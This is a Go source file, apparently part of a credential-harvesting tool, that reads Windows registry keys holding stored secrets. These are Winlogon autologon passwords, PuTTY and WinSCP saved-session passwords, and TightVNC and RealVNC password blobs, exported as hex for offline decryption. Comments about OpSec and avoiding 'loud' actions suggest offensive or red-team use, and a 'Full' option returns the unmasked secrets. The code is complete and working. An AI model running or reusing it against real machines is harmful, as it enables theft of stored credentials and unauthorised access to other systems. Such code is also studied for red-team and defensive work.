//go:build windows

package harvest

import (
	"context"
	"encoding/hex"
	"fmt"

	"golang.org/x/sys/windows/registry"
)

// collectRegistry reads a curated set of *user-readable* Windows registry
// locations that commonly hold credentials: Winlogon autologon, PuTTY/WinSCP
// sessions, and VNC server passwords. It intentionally does NOT touch SAM /
// SECURITY / LSA secrets — those require SYSTEM, involve locked hives, and are
// among the loudest actions on Windows. That deeper extraction is left to
// dedicated tooling and flagged in the OpSec warning.
func collectRegistry(ctx context.Context, opt Options) ([]Finding, error) {
	var out []Finding

	// Autologon credentials (HKLM, usually readable by standard users).
	out = append(out, regValues(registry.LOCAL_MACHINE,
		`SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`,
		"winlogon_autologon",
		[]string{"DefaultUserName", "DefaultDomainName", "DefaultPassword", "AltDefaultUserName", "AltDefaultPassword"},
		[]string{"DefaultPassword", "AltDefaultPassword"}, opt)...)

	// PuTTY saved sessions (HKCU).
	out = append(out, regSessions(registry.CURRENT_USER,
		`Software\SimonTatham\PuTTY\Sessions`,
		"putty_session",
		[]string{"HostName", "UserName", "PublicKeyFile", "ProxyUsername", "ProxyPassword"},
		[]string{"ProxyPassword"}, opt)...)

	// WinSCP saved sessions (HKCU). Password is stored with a reversible scheme.
	out = append(out, regSessions(registry.CURRENT_USER,
		`Software\Martin Prikryl\WinSCP 2\Sessions`,
		"winscp_session",
		[]string{"HostName", "UserName", "Password", "ProxyPassword"},
		[]string{"Password", "ProxyPassword"}, opt)...)

	// VNC server passwords (obfuscated, decrypt offline).
	out = append(out, regBinary(registry.CURRENT_USER, `Software\TightVNC\Server`,
		"tightvnc_password", []string{"Password", "PasswordViewOnly"}, opt)...)
	out = append(out, regBinary(registry.LOCAL_MACHINE, `SOFTWARE\RealVNC\vncserver`,
		"realvnc_password", []string{"Password"}, opt)...)

	if err := ctx.Err(); err != nil {
		return out, err
	}
	return out, nil
}

// regValues reads named string values from a single key. secretNames lists the
// value names whose content must be masked in the preview.
func regValues(root registry.Key, path, typ string, names, secretNames []string, opt Options) []Finding {
	k, err := registry.OpenKey(root, path, registry.QUERY_VALUE)
	if err != nil {
		return nil
	}
	defer k.Close()

	secret := toSet(secretNames)
	var out []Finding
	for _, name := range names {
		v, _, err := k.GetStringValue(name)
		if err != nil || v == "" {
			continue
		}
		out = append(out, regFinding(typ, path+`\`+name, name, v, secret[name], opt))
	}
	return out
}

// regSessions enumerates subkeys (saved sessions) and reads named values from
// each, prefixing the finding path with the session name.
func regSessions(root registry.Key, path, typ string, names, secretNames []string, opt Options) []Finding {
	base, err := registry.OpenKey(root, path, registry.ENUMERATE_SUB_KEYS)
	if err != nil {
		return nil
	}
	defer base.Close()

	sessions, err := base.ReadSubKeyNames(-1)
	if err != nil {
		return nil
	}
	secret := toSet(secretNames)
	var out []Finding
	for _, s := range sessions {
		k, err := registry.OpenKey(root, path+`\`+s, registry.QUERY_VALUE)
		if err != nil {
			continue
		}
		for _, name := range names {
			v, _, err := k.GetStringValue(name)
			if err != nil || v == "" {
				continue
			}
			out = append(out, regFinding(typ, path+`\`+s+`\`+name, s+"/"+name, v, secret[name], opt))
		}
		k.Close()
	}
	return out
}

// regBinary reads binary values (e.g. obfuscated VNC passwords) and reports them
// hex-encoded for offline decryption.
func regBinary(root registry.Key, path, typ string, names []string, opt Options) []Finding {
	k, err := registry.OpenKey(root, path, registry.QUERY_VALUE)
	if err != nil {
		return nil
	}
	defer k.Close()

	var out []Finding
	for _, name := range names {
		b, _, err := k.GetBinaryValue(name)
		if err != nil || len(b) == 0 {
			continue
		}
		enc := hex.EncodeToString(b)
		f := Finding{
			Collector: CollectorRegistry,
			Type:      typ,
			Path:      path + `\` + name,
			Encrypted: true,
			Preview:   fmt.Sprintf("%d-byte obfuscated blob", len(b)),
			Detail:    "decrypt offline (VNC fixed-key DES)",
		}
		if opt.Full {
			f.Value = "hex:" + enc
		}
		out = append(out, f)
	}
	return out
}

// regFinding builds a finding for a single string registry value, masking it if
// it is a secret-bearing value name.
func regFinding(typ, path, label, value string, isSecret bool, opt Options) Finding {
	f := Finding{
		Collector: CollectorRegistry,
		Type:      typ,
		Path:      path,
		Detail:    label,
	}
	if isSecret {
		f.Preview = mask(value)
		if opt.Full {
			f.Value = value
		}
	} else {
		// Non-secret context (hostname/username) — safe to show, still capped.
		f.Preview = value
		if len(f.Preview) > 64 {
			f.Preview = f.Preview[:61] + "..."
		}
		if opt.Full {
			f.Value = value
		}
	}
	return f
}

func toSet(ss []string) map[string]bool {
	m := make(map[string]bool, len(ss))
	for _, s := range ss {
		m[s] = true
	}
	return m
}
